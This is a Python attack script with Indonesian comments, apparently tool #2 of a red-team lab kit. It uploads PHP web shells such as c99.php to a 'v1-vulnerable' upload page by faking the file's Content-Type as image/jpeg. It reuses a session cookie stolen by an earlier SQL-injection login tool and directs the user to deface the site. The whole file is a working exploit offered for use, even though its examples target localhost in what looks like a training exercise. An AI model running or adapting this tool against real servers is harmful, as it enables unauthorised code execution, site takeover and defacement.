#!/usr/bin/env python3
"""
╔══════════════════════════════════════════╗
║  TOOL #2: UPLOAD WEB SHELL              ║
║  Dibuat oleh: Red Team 2 — PoC Developer      ║
║  Dibuat oleh: Red Team 2 (Exploit)       ║
╚══════════════════════════════════════════╝

Fungsi:
  Upload shell.php (Red Team 2 custom shell) ke target v1-vulnerable
  dengan Content-Type spoofing. Memanfaatkan celah validasi upload yang
  hanya mengecek Content-Type header.

  PAYLOAD UTAMA: shell.php (☠️ Red Team 2 Shell — dark hacker aesthetic)

Usage:
  python3 upload_webshell.py http://127.0.0.1:8000                 # upload shell.php
  python3 upload_webshell.py http://127.0.0.1:8000 --payload c99.php
  python3 upload_webshell.py http://127.0.0.1:8000 --payload webshell.php
  python3 upload_webshell.py http://127.0.0.1:8000 --payload shell.php --name backup.php

Output:
  - URL webshell yang berhasil diupload
  - Disimpan ke file webshell_url.txt
"""

import os
import sys
import requests
from urllib.parse import urljoin


BANNER = """
  ┌─────────────────────────────────────┐
  │  🐚 UPLOAD WEB SHELL — Red Team 2        │
  │  Target: v1-vulnerable upload.php   │
  └─────────────────────────────────────┘
"""

BASE_DIR = os.path.dirname(os.path.abspath(__file__))


def main():
    if len(sys.argv) < 2:
        print("Usage: python3 upload_webshell.py <TARGET_URL> [--payload FILE] [--name NAME]")
        print("Contoh: python3 upload_webshell.py http://127.0.0.1:8000")
        print("        python3 upload_webshell.py http://127.0.0.1:8000 --payload c99.php --name backup.php")
        sys.exit(1)

    base_url = sys.argv[1].rstrip("/")

    # Parse optional args — PAYLOAD UTAMA = shell.php
    payload_file = "shell.php"
    upload_name = None  # kalau pengen rename pas upload

    if "--payload" in sys.argv:
        idx = sys.argv.index("--payload")
        if idx + 1 < len(sys.argv):
            payload_file = sys.argv[idx + 1]

    if "--name" in sys.argv:
        idx = sys.argv.index("--name")
        if idx + 1 < len(sys.argv):
            upload_name = sys.argv[idx + 1]

    payload_path = os.path.join(BASE_DIR, payload_file)

    if not os.path.exists(payload_path):
        print(f"[-] File payload tidak ditemukan: {payload_path}")
        print(f"    Tersedia: shell.php, c99.php, webshell.php")
        sys.exit(1)

    # Baca cookie dari file (hasil tool #1)
    cookie_file = os.path.join(BASE_DIR, "cookie.txt")
    if not os.path.exists(cookie_file):
        print(f"[-] File cookie.txt tidak ditemukan!")
        print(f"    Jalankan dulu: python3 sqli_login.py {base_url}")
        sys.exit(1)

    with open(cookie_file) as f:
        phpsessid = f.read().strip()

    if not phpsessid:
        print("[-] Cookie kosong. Jalankan sqli_login.py dulu.")
        sys.exit(1)

    print(BANNER)
    print(f"[*] Target: {base_url}/upload.php")
    print(f"[*] Payload: {payload_file}")
    print(f"[*] PHPSESSID: {phpsessid[:16]}...")
    print(f"[*] Content-Type spoof: image/jpeg")

    # Baca file payload
    with open(payload_path, "rb") as fp:
        payload_bytes = fp.read()

    # Nama file untuk upload (bisa ganti nama)
    filename = upload_name if upload_name else os.path.basename(payload_path)
    print(f"[*] Upload sebagai: {filename}")

    # ================================================================
    # EKSPLOITASI: Upload dengan Content-Type spoofed ke image/jpeg
    # Server cuma cek Content-Type header, bukan isi file!
    # ================================================================
    upload_url = urljoin(base_url, "/upload.php")

    sess = requests.Session()
    sess.cookies.set("PHPSESSID", phpsessid)

    # Craft multipart upload dengan Content-Type spoofing
    files_payload = (
        "file",
        (filename, payload_bytes, "image/jpeg"),  # <-- SPOOFED!
    )

    try:
        resp = sess.post(upload_url, files=[files_payload], timeout=15)
    except requests.RequestException as e:
        print(f"[-] Upload gagal: {e}")
        sys.exit(1)

    print(f"[*] HTTP Status: {resp.status_code}")

    try:
        data = resp.json()
        print(f"[*] Response: {data}")
    except Exception:
        print(f"[*] Response: {resp.text[:200]}")

    if resp.status_code == 200:
        webshell_url = urljoin(base_url, f"/uploads/{filename}")
        print(f"\n[+] WEBSHELL BERHASIL DIUPLOAD!")
        print(f"[+] URL: {webshell_url}")

        # Simpan URL
        with open("webshell_url.txt", "w") as f:
            f.write(webshell_url)
        print(f"[+] URL disimpan ke webshell_url.txt")

        print(f"\n[*] Buka browser, akses URL webshell untuk deface!")
        print(f"    ATAU jalankan: python3 deface.py {base_url}")
    else:
        print(f"[-] Upload GAGAL — pertahanan upload aktif!")
        sys.exit(1)


if __name__ == "__main__":
    main()
